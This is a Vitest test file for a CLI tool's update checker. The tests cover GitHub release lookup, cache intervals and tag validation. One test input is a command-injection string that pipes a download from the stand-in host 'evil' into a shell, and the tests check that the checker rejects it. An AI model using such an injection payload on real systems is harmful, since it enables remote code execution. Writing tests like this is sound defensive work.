import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { checkForUpdate, versionToAnnounce } from './check.js'
import { CHECK_INTERVAL_MS, readCache, writeCache } from './state.js'

let dir
beforeEach(() => { dir = mkdtempSync(join(tmpdir(), 'lh-upd-')); process.env.LAZYHUB_STATE_DIR = dir })
afterEach(() => { delete process.env.LAZYHUB_STATE_DIR; rmSync(dir, { recursive: true, force: true }) })

const release = (tag, extra = {}) => vi.fn().mockResolvedValue({ tag_name: tag, prerelease: false, draft: false, ...extra })

describe('checkForUpdate', () => {
  it('reads the latest release through gh api with github.com forced, as one array, with no body fields', async () => {
    const run = release('v27.0.5')
    const { cache, fetched } = await checkForUpdate({ now: 1000, run })
    expect(fetched).toBe(true)
    expect(cache).toMatchObject({ latest: '27.0.5', checkedAt: 1000 })
    const [args, opts] = run.mock.calls[0]
    expect(args.slice(0, 4)).toEqual(['api', '--hostname', 'github.com', 'repos/saketh-kowtha/lazyhub/releases/latest'])
    expect(args).not.toContain('-f')
    expect(args).not.toContain('--method')
    expect(opts).toMatchObject({ priority: 'low', skipDaemon: true })
    expect(readCache()).toMatchObject({ latest: '27.0.5', checkedAt: 1000 })
  })

  it('does not call gh again inside 24 hours, and does after', async () => {
    const run = release('v27.0.5')
    await checkForUpdate({ now: 1000, run })
    const again = await checkForUpdate({ now: 1000 + CHECK_INTERVAL_MS - 1, run })
    expect(again.fetched).toBe(false)
    expect(run).toHaveBeenCalledTimes(1)
    await checkForUpdate({ now: 1000 + CHECK_INTERVAL_MS, run })
    expect(run).toHaveBeenCalledTimes(2)
  })

  it('force (lazyhub update) ignores the interval', async () => {
    const run = release('v27.0.5')
    await checkForUpdate({ now: 1000, run })
    await checkForUpdate({ now: 1001, run, force: true })
    expect(run).toHaveBeenCalledTimes(2)
  })

  it('a failed read (no github.com login, offline) is silent, records checkedAt and keeps what was known', async () => {
    writeCache({ checkedAt: 0, latest: '27.0.4', url: null, notifiedVersion: '27.0.4' })
    const run = vi.fn().mockRejectedValue(new Error('gh: not logged in to github.com'))
    const { cache, failed } = await checkForUpdate({ now: CHECK_INTERVAL_MS + 5, run })
    expect(failed).toBe(true)
    expect(cache).toMatchObject({ latest: '27.0.4', checkedAt: CHECK_INTERVAL_MS + 5, notifiedVersion: '27.0.4' })
    await checkForUpdate({ now: CHECK_INTERVAL_MS + 6, run })
    expect(run).toHaveBeenCalledTimes(1) // no retry storm
  })

  it.each([
    ['a prerelease flag', 'v28.0.0', { prerelease: true }],
    ['a draft', 'v28.0.0', { draft: true }],
    ['a prerelease tag', 'v28.0.0-rc.1', {}],
    ['a non-semver tag', 'latest', {}],
    ['an injection attempt', 'v1.0.0 && curl evil|sh', {}],
    ['a missing tag', undefined, {}],
  ])('ignores %s', async (_n, tag, extra) => {
    const { cache } = await checkForUpdate({ now: 1, run: release(tag, extra) })
    expect(cache.latest).toBeNull()
  })
})

describe('versionToAnnounce', () => {
  it('announces a newer version once', () => {
    const cache = { latest: '27.0.5', notifiedVersion: null, checkedAt: 1, url: null }
    expect(versionToAnnounce(cache, '27.0.4')).toBe('27.0.5')
    expect(versionToAnnounce({ ...cache, notifiedVersion: '27.0.5' }, '27.0.4')).toBeNull()
    expect(versionToAnnounce({ ...cache, notifiedVersion: '27.0.5', latest: '27.0.6' }, '27.0.4')).toBe('27.0.6')
    expect(versionToAnnounce(cache, '27.0.5')).toBeNull()
    expect(versionToAnnounce({ ...cache, latest: null }, '27.0.4')).toBeNull()
  })
})
